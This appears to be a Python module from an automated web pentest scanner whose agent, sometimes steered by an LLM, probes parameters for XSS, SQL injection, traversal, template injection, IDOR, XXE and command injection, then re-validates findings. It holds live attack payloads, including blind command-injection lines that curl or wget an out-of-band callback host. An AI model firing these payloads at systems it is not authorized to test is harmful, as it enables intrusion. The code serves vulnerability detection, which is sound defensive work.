"""Agentic, adaptive pentest + PoC validation (features 1 and 5).

Instead of firing a fixed payload list, the agent observes each response and
decides what to try next — a small ReAct-style loop. When an OpenAI key is
available the LLM drives payload selection and the confirmation verdict; without
a key the agent falls back to a solid deterministic probe set so the tool still
works offline.

Every parameter is probed across the input surface: GET query strings, POST form
bodies, and JSON bodies. A separate validation pass re-tests each candidate with
an unambiguous marker to confirm it and drop false positives. When an OOB
collaborator is configured, blind SSRF/XXE/RCE are confirmed by a callback.
"""

from __future__ import annotations

import random
import re
import string
import time
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse

from .models import Finding, Endpoint
from . import injection

SQL_ERROR_SIGNATURES = [
    "sql syntax",
    "mysql_fetch",
    "you have an error in your sql",
    "ora-0",
    "postgresql",
    "sqlite_",
    "unclosed quotation mark",
    "odbc sql server driver",
    "warning: pg_",
    "supplied argument is not a valid mysql",
]

# Deterministic seed payloads the agent starts from before adapting.
XSS_SEEDS = [
    "<svg/onload=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "<script>alert(1)</script>",
]
SQLI_SEEDS = ["'", "' OR '1'='1", "1' AND '1'='2", "1 OR 1=1"]


def _marker() -> str:
    return "zq" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6))


def _set_param(url: str, param: str, value: str) -> str:
    parsed = urlparse(url)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    query[param] = value
    new_q = urlencode(query)
    return urlunparse(parsed._replace(query=new_q))


def _reflected_unescaped(marker_payload: str, marker: str, body: str) -> bool:
    """True if the payload appears with its angle brackets intact (unescaped)."""
    if marker not in body:
        return False
    # If the raw dangerous chars survive next to the marker, it's likely injectable.
    idx = body.find(marker)
    window = body[max(0, idx - 40) : idx + 60]
    return ("<" in marker_payload and "<" in window) or ("onerror" in window) or (
        "onload" in window
    )


class Target:
    """One injectable input: a parameter reachable via a specific request shape.

    kind is one of ``query`` (GET query string), ``form`` (POST form body), or
    ``json`` (POST JSON body).
    """

    __slots__ = ("url", "param", "method", "kind")

    def __init__(self, url: str, param: str, method: str = "GET", kind: str = "query") -> None:
        self.url = url
        self.param = param
        self.method = method
        self.kind = kind

    def label(self) -> str:
        return f"{self.method} {self.url} (param: {self.param})"


class PentestAgent:
    def __init__(self, client, llm, config, oob=None) -> None:
        self.client = client
        self.llm = llm
        self.config = config
        self.oob = oob
        self._pending_oob: list[tuple[str, Finding]] = []

    # -- request helper ----------------------------------------------------
    def _send(self, tgt: "Target", value: str, allow_redirects: bool = True):
        if tgt.method == "GET":
            return self.client.get(
                _set_param(tgt.url, tgt.param, value), allow_redirects=allow_redirects
            )
        if tgt.kind == "json":
            return self.client.post(
                tgt.url, json={tgt.param: value}, allow_redirects=allow_redirects
            )
        return self.client.post(
            tgt.url, data={tgt.param: value}, allow_redirects=allow_redirects
        )

    def _meta(self, tgt: "Target", **extra) -> dict:
        m = {"param": tgt.param, "url": tgt.url, "method": tgt.method, "kind": tgt.kind}
        m.update(extra)
        return m

    # -- public ------------------------------------------------------------
    def run(self, base_url: str, endpoints: list[Endpoint]) -> list[Finding]:
        findings: list[Finding] = []
        targets = self._select_targets(base_url, endpoints)
        cmdi_budget = getattr(self.config, "cmdi_max_targets", 4)
        for idx, tgt in enumerate(targets):
            try:
                findings.extend(self._probe_target(tgt, allow_cmdi=idx < cmdi_budget))
            except Exception:
                continue
        # XXE is body-based, not per-parameter: POST an XML entity to a few
        # distinct endpoint URLs.
        xxe_urls = self._xxe_targets(base_url, endpoints)
        for xurl in xxe_urls:
            try:
                xxe = self._probe_xxe(xurl)
            except Exception:
                continue
            if xxe:
                findings.append(xxe)

        # Out-of-band probing for blind SSRF / XXE / RCE.
        if self.oob is not None:
            for idx, tgt in enumerate(targets):
                try:
                    self._oob_probe(tgt, allow_rce=idx < cmdi_budget)
                except Exception:
                    continue
            for xurl in xxe_urls:
                try:
                    self._oob_xxe(xurl)
                except Exception:
                    continue
            self._resolve_oob(findings)

        # Validate everything active/agent-sourced to cut false positives.
        if self.config.validate_findings:
            for f in findings:
                self._validate(f)
        return findings

    def _select_targets(self, base_url: str, endpoints: list[Endpoint]) -> list["Target"]:
        targets: list[Target] = []
        seen: set[tuple[str, str, str]] = set()

        def add(url: str, param: str, method: str = "GET", kind: str = "query"):
            key = (urlparse(url).path, param, kind)
            if key not in seen:
                seen.add(key)
                targets.append(Target(url, param, method, kind))

        for ep in endpoints:
            for p in ep.params:
                add(ep.url, p)
            for form in ep.forms:
                method = form.get("method", "GET").upper()
                for name in form.get("inputs", []):
                    if method == "POST":
                        add(form["action"], name, "POST", "form")
                        # API-looking endpoints are usually JSON — fuzz that too.
                        if re.search(r"/(api|graphql|v\d)/", urlparse(form["action"]).path, re.I):
                            add(form["action"], name, "POST", "json")
                    else:
                        add(form["action"], name, "GET", "query")
        # Always give the base URL a generic probe param, like the original tool.
        if not targets:
            add(base_url, "q")
            add(base_url, "id")
        return targets[: getattr(self.config, "agent_max_targets", 12)]

    def _xxe_targets(self, base_url: str, endpoints: list[Endpoint]) -> list[str]:
        """Distinct URLs (by path) to try an XXE POST against, base URL first."""
        urls: list[str] = [base_url]
        seen = {urlparse(base_url).path}
        for ep in endpoints:
            path = urlparse(ep.url).path
            if path not in seen:
                seen.add(path)
                urls.append(ep.url)
        return urls[: getattr(self.config, "xxe_max_targets", 5)]

    # -- per-target probing ------------------------------------------------
    def _probe_target(self, tgt: "Target", allow_cmdi: bool = True) -> list[Finding]:
        start = time.monotonic()
        try:
            baseline = self._send(tgt, _marker())
        except Exception:
            return []
        baseline_body = baseline.text
        baseline_len = len(baseline_body)
        baseline_secs = time.monotonic() - start

        findings: list[Finding] = []
        for probe in (
            self._probe_xss(tgt, baseline_body),
            self._probe_sqli(tgt, baseline_len),
            self._probe_open_redirect(tgt),
            self._probe_traversal(tgt, baseline_body),
            self._probe_ssti(tgt),
            self._probe_idor(tgt),
            self._probe_cmdi(tgt, baseline_secs) if allow_cmdi else None,
        ):
            if probe:
                findings.append(probe)
        return findings

    def _probe_open_redirect(self, tgt: "Target") -> Finding | None:
        if not injection.param_looks_url_bound(tgt.param):
            return None
        for payload in injection.redirect_payloads():
            try:
                r = self._send(tgt, payload, allow_redirects=False)
            except Exception:
                break
            location = r.headers.get("Location", "")
            if injection.redirects_to_host(location, r.text, injection.CANARY_HOST):
                return Finding(
                    issue="Open redirect / SSRF: user-controlled parameter drives the target host",
                    severity="Medium",
                    category="Open Redirect / SSRF",
                    impact="Attackers can redirect victims to phishing sites or coerce "
                    "the server into requesting internal hosts",
                    recommendation="Validate the destination against an allowlist; never "
                    "redirect or fetch based on raw user input",
                    location=tgt.label(),
                    confidence=0.6,
                    source="agent",
                    evidence=f"payload={payload!r} -> Location/redirect to canary host",
                    meta=self._meta(tgt, canary=injection.CANARY_HOST),
                )
        return None

    def _probe_traversal(self, tgt: "Target", baseline_body: str) -> Finding | None:
        base_sig = injection.lfi_signature(baseline_body)
        for payload in injection.TRAVERSAL_PAYLOADS:
            try:
                r = self._send(tgt, payload)
            except Exception:
                break
            sig = injection.lfi_signature(r.text)
            if sig and sig != base_sig:
                return Finding(
                    issue="Path traversal / local file inclusion: system file read back",
                    severity="Critical",
                    category="Path Traversal",
                    impact="Arbitrary files on the server can be read (config, secrets, source)",
                    recommendation="Resolve and canonicalize paths, reject '..' segments, "
                    "and serve files from a fixed base directory only",
                    location=tgt.label(),
                    confidence=0.8,
                    source="agent",
                    evidence=f"payload={payload!r} -> leaked {sig}",
                    meta=self._meta(tgt),
                )
        return None

    def _probe_cmdi(self, tgt: "Target", baseline_secs: float) -> Finding | None:
        sleep_secs = 5
        # Only a couple of payloads: each one costs ~sleep_secs of wall time.
        for payload in injection.cmdi_payloads(sleep_secs)[:2]:
            start = time.monotonic()
            try:
                self._send(tgt, payload)
            except Exception:
                break
            elapsed = time.monotonic() - start
            if injection.is_time_delayed(baseline_secs, elapsed, sleep_secs):
                return Finding(
                    issue="OS command injection (time-based): injected sleep delayed the response",
                    severity="Critical",
                    category="Command Injection",
                    impact="Attackers can execute arbitrary operating-system commands on the server",
                    recommendation="Never pass user input to a shell; use parameterized "
                    "APIs and strict allowlists for any command arguments",
                    location=tgt.label(),
                    confidence=0.65,
                    source="agent",
                    evidence=f"payload={payload!r} delayed response to {elapsed:.1f}s "
                    f"(baseline {baseline_secs:.1f}s)",
                    meta=self._meta(tgt, sleep=sleep_secs),
                )
        return None

    def _probe_ssti(self, tgt: "Target") -> Finding | None:
        marker = _marker()
        for payload in injection.ssti_payloads(marker):
            try:
                r = self._send(tgt, payload)
            except Exception:
                break
            if injection.ssti_evaluated(marker, r.text):
                return Finding(
                    issue="Server-side template injection: template engine evaluated injected expression",
                    severity="Critical",
                    category="Server-Side Template Injection",
                    impact="Arbitrary code execution on the server via the template engine",
                    recommendation="Never render user input as a template; pass it as data "
                    "to a sandboxed engine and avoid string concatenation into templates",
                    location=tgt.label(),
                    confidence=0.8,
                    source="agent",
                    evidence=f"payload={payload!r} -> {marker}{injection.SSTI_A * injection.SSTI_B} in response",
                    meta=self._meta(tgt),
                )
        return None

    def _probe_idor(self, tgt: "Target") -> Finding | None:
        # IDOR reasoning only applies to a numeric object id in the GET query.
        if tgt.kind != "query" or not injection.param_looks_object_ref(tgt.param):
            return None
        current = dict(parse_qsl(urlparse(tgt.url).query, keep_blank_values=True)).get(
            tgt.param, ""
        )
        if not current.isdigit():
            return None
        cur = int(current)
        try:
            base = self.client.get(tgt.url)
        except Exception:
            return None
        if base.status_code != 200:
            return None
        for neighbor in (cur - 1, cur + 1):
            if neighbor < 0:
                continue
            try:
                r = self.client.get(_set_param(tgt.url, tgt.param, str(neighbor)))
            except Exception:
                continue
            if injection.idor_signal(base.text, r.status_code, r.text):
                return Finding(
                    issue="Possible IDOR: adjacent object id returned a different valid record",
                    severity="Medium",
                    category="Insecure Direct Object Reference (IDOR)",
                    impact="Users may access other users' objects by changing the id "
                    "(requires manual verification with separate accounts)",
                    recommendation="Enforce per-object authorization on every request; do "
                    "not rely on unguessable ids alone",
                    location=tgt.label(),
                    confidence=0.35,
                    source="agent",
                    evidence=f"{tgt.param}={cur} and {tgt.param}={neighbor} both return distinct HTTP 200 objects",
                    meta=self._meta(tgt, manual_review=True),
                )
        return None

    def _probe_xxe(self, url: str) -> Finding | None:
        marker = _marker()
        payload = injection.xxe_payload(marker)
        try:
            r = self.client.post(
                url, data=payload, headers={"Content-Type": "application/xml"}
            )
        except Exception:
            return None
        sig = injection.lfi_signature(r.text)
        if sig:
            return Finding(
                issue="XML external entity (XXE): server parsed an external file entity",
                severity="Critical",
                category="XML External Entity (XXE)",
                impact="Arbitrary local files can be read and the server coerced into "
                "internal requests (SSRF)",
                recommendation="Disable external entity and DTD processing in the XML parser",
                location=url,
                confidence=0.8,
                source="agent",
                evidence=f"XML entity payload -> leaked {sig}",
                meta={"xxe": True, "url": url},
            )
        return None

    def _probe_xss(self, tgt: "Target", baseline_body: str) -> Finding | None:
        history: list[dict] = []
        seeds = list(XSS_SEEDS)
        for step in range(self.config.agent_max_steps):
            marker = _marker()
            if step < len(seeds):
                payload = marker + seeds[step]
            else:
                payload = self._agent_next_payload("xss", tgt, history, marker)
                if not payload:
                    break
                payload = marker + payload if marker not in payload else payload
            try:
                r = self._send(tgt, payload)
            except Exception:
                break
            reflected = marker in r.text
            unescaped = _reflected_unescaped(payload, marker, r.text)
            history.append(
                {"payload": payload, "reflected": reflected, "unescaped": unescaped,
                 "status": r.status_code}
            )
            if unescaped:
                return Finding(
                    issue="Reflected XSS: payload reflected without output encoding",
                    severity="High",
                    category="XSS Vulnerabilities",
                    impact="Attacker-controlled script can execute in the victim's browser",
                    recommendation="Context-aware output encoding + Content-Security-Policy",
                    location=tgt.label(),
                    confidence=0.7,
                    source="agent",
                    evidence=f"payload={payload!r} reflected unescaped",
                    meta=self._meta(tgt, steps=len(history)),
                )
        return None

    def _probe_sqli(self, tgt: "Target", baseline_len: int) -> Finding | None:
        history: list[dict] = []
        seeds = list(SQLI_SEEDS)
        for step in range(self.config.agent_max_steps):
            if step < len(seeds):
                payload = seeds[step]
            else:
                m = _marker()
                payload = self._agent_next_payload("sqli", tgt, history, m)
                if not payload:
                    break
            try:
                r = self._send(tgt, payload)
            except Exception:
                break
            body = r.text.lower()
            err = next((s for s in SQL_ERROR_SIGNATURES if s in body), "")
            len_delta = abs(len(r.text) - baseline_len)
            history.append(
                {"payload": payload, "error": err, "len_delta": len_delta,
                 "status": r.status_code}
            )
            if err:
                return Finding(
                    issue="SQL injection: database error triggered by injected input",
                    severity="Critical",
                    category="SQL Injection",
                    impact="Database contents may be read or modified",
                    recommendation="Use parameterized queries / prepared statements",
                    location=tgt.label(),
                    confidence=0.75,
                    source="agent",
                    evidence=f"payload={payload!r} -> error signature {err!r}",
                    meta=self._meta(tgt, steps=len(history)),
                )
        return None

    # -- out-of-band (blind) probing --------------------------------------
    def _oob_probe(self, tgt: "Target", allow_rce: bool) -> None:
        # Blind SSRF: point a url-bound parameter at our collaborator.
        if injection.param_looks_url_bound(tgt.param):
            token = self.oob.new_token()
            try:
                self._send(tgt, self.oob.payload_url(token))
            except Exception:
                pass
            self._pending_oob.append((
                token,
                Finding(
                    issue="Blind SSRF: server fetched an attacker-controlled URL (out-of-band)",
                    severity="High",
                    category="Open Redirect / SSRF",
                    impact="The server can be coerced into requesting internal or external "
                    "hosts, reaching cloud metadata and internal services",
                    recommendation="Validate outbound URLs against an allowlist and block "
                    "internal address ranges",
                    location=tgt.label(),
                    confidence=0.9,
                    source="agent",
                    validation="confirmed",
                    evidence="OOB callback received from the target",
                    meta=self._meta(tgt, oob=True),
                ),
            ))
        # Blind RCE: inject a command that calls back to our collaborator.
        if allow_rce:
            token = self.oob.new_token()
            url = self.oob.payload_url(token)
            for payload in (f"; curl -s {url}", f"| wget -qO- {url}", f"$(curl -s {url})"):
                try:
                    self._send(tgt, payload)
                except Exception:
                    break
            self._pending_oob.append((
                token,
                Finding(
                    issue="Blind OS command injection: injected command called back (out-of-band)",
                    severity="Critical",
                    category="Command Injection",
                    impact="Attackers can execute arbitrary operating-system commands on the server",
                    recommendation="Never pass user input to a shell; use parameterized APIs",
                    location=tgt.label(),
                    confidence=0.9,
                    source="agent",
                    validation="confirmed",
                    evidence="OOB callback received from the target",
                    meta=self._meta(tgt, oob=True),
                ),
            ))

    def _oob_xxe(self, url: str) -> None:
        token = self.oob.new_token()
        payload = (
            '<?xml version="1.0"?>\n'
            f'<!DOCTYPE data [<!ENTITY xxe SYSTEM "{self.oob.payload_url(token)}">]>\n'
            "<data>&xxe;</data>"
        )
        try:
            self.client.post(url, data=payload, headers={"Content-Type": "application/xml"})
        except Exception:
            pass
        self._pending_oob.append((
            token,
            Finding(
                issue="Blind XXE: XML parser fetched an external entity (out-of-band)",
                severity="Critical",
                category="XML External Entity (XXE)",
                impact="External entity processing enables file read and SSRF",
                recommendation="Disable external entity and DTD processing in the XML parser",
                location=url,
                confidence=0.9,
                source="agent",
                validation="confirmed",
                evidence="OOB callback received from the target",
                meta={"xxe": True, "url": url, "oob": True},
            ),
        ))

    def _resolve_oob(self, findings: list[Finding]) -> None:
        if not self._pending_oob:
            return
        # Give slow callbacks a moment to arrive, then keep only confirmed ones.
        time.sleep(getattr(self.config, "oob_wait", 3.0))
        for token, finding in self._pending_oob:
            if self.oob.was_hit(token):
                findings.append(finding)
        self._pending_oob.clear()

    # -- LLM policy --------------------------------------------------------
    def _agent_next_payload(
        self, vuln: str, tgt: "Target", history: list[dict], marker: str
    ) -> str:
        if not (self.config.agent_enabled and self.llm.available):
            return ""
        system = (
            "You are an authorized web-app pentest agent. You are testing a single "
            "parameter for a specific vulnerability class on a target the user owns. "
            "Given the history of attempts and observations, propose ONE next payload "
            "most likely to confirm the issue. Prefer minimal, high-signal payloads. "
            "Do not explain."
        )
        prompt = (
            f"Vulnerability class: {vuln}\n"
            f"Request: {tgt.method} {tgt.url}\nParameter: {tgt.param} (in {tgt.kind})\n"
            f"Unique marker to embed so reflection is detectable: {marker}\n"
            f"Attempt history (payload -> observation): {history}\n"
            'Return JSON: {"payload": "<next payload string>", "reason": "<short>"}'
        )
        data = self.llm.chat_json(prompt, system=system, max_tokens=200)
        payload = (data or {}).get("payload", "")
        return payload if isinstance(payload, str) else ""

    # -- PoC validation (feature 5) ---------------------------------------
    def _target_from_finding(self, finding: Finding) -> "Target | None":
        url = finding.meta.get("url")
        param = finding.meta.get("param")
        if not url or not param:
            return None
        return Target(url, param, finding.meta.get("method", "GET"),
                      finding.meta.get("kind", "query"))

    def _validate(self, finding: Finding) -> None:
        if finding.source not in ("agent", "active"):
            return
        # OOB findings are already proven by a callback.
        if finding.meta.get("oob"):
            return

        # XXE is body-based (no query parameter), so validate it before the
        # parameter guard below.
        if finding.category == "XML External Entity (XXE)":
            url = finding.meta.get("url", "")
            if not url.startswith("http"):
                return
            if self._probe_xxe(url):
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: external entity re-read a system file"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)
            return

        tgt = self._target_from_finding(finding)
        if tgt is None:
            return

        if finding.category == "XSS Vulnerabilities":
            marker = _marker()
            payload = f"{marker}<svg/onload=alert(1)>"
            try:
                r = self._send(tgt, payload)
            except Exception:
                return
            if _reflected_unescaped(payload, marker, r.text):
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.2)
                finding.evidence += " | validated: marker reflected unescaped"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.4)

        elif finding.category == "SQL Injection":
            # Boolean differential: a TRUE clause vs a FALSE clause should differ.
            try:
                t = self._send(tgt, "1' OR '1'='1")
                fbody = self._send(tgt, "1' AND '1'='2")
            except Exception:
                return
            has_error = any(s in (t.text.lower()) for s in SQL_ERROR_SIGNATURES)
            differs = abs(len(t.text) - len(fbody.text)) > 40
            if has_error or differs:
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: boolean/error differential"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)

        elif finding.category == "Path Traversal":
            try:
                r = self._send(tgt, injection.TRAVERSAL_PAYLOADS[0])
            except Exception:
                return
            if injection.lfi_signature(r.text):
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: system-file signature re-observed"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)

        elif finding.category == "Server-Side Template Injection":
            # Re-confirm with different factors so a fixed reflected "1000448"
            # cannot masquerade as template evaluation.
            marker = _marker()
            try:
                r = self._send(tgt, marker + "{{13*17}}")
            except Exception:
                return
            if f"{marker}221" in r.text:
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: second expression (13*17=221) evaluated"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)

        elif finding.category == "Open Redirect / SSRF":
            try:
                r = self._send(tgt, injection.redirect_payloads()[0], allow_redirects=False)
            except Exception:
                return
            if injection.redirects_to_host(
                r.headers.get("Location", ""), r.text, injection.CANARY_HOST
            ):
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: redirect to canary re-observed"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)

        elif finding.category == "Command Injection":
            sleep_secs = int(finding.meta.get("sleep", 5))
            try:
                s0 = time.monotonic()
                self._send(tgt, _marker())
                base = time.monotonic() - s0
                s1 = time.monotonic()
                self._send(tgt, f"; sleep {sleep_secs}")
                delayed = time.monotonic() - s1
            except Exception:
                return
            if injection.is_time_delayed(base, delayed, sleep_secs):
                finding.validation = "confirmed"
                finding.confidence = min(0.95, finding.confidence + 0.15)
                finding.evidence += " | validated: time delay reproduced"
            else:
                finding.validation = "false_positive"
                finding.confidence = max(0.1, finding.confidence - 0.3)
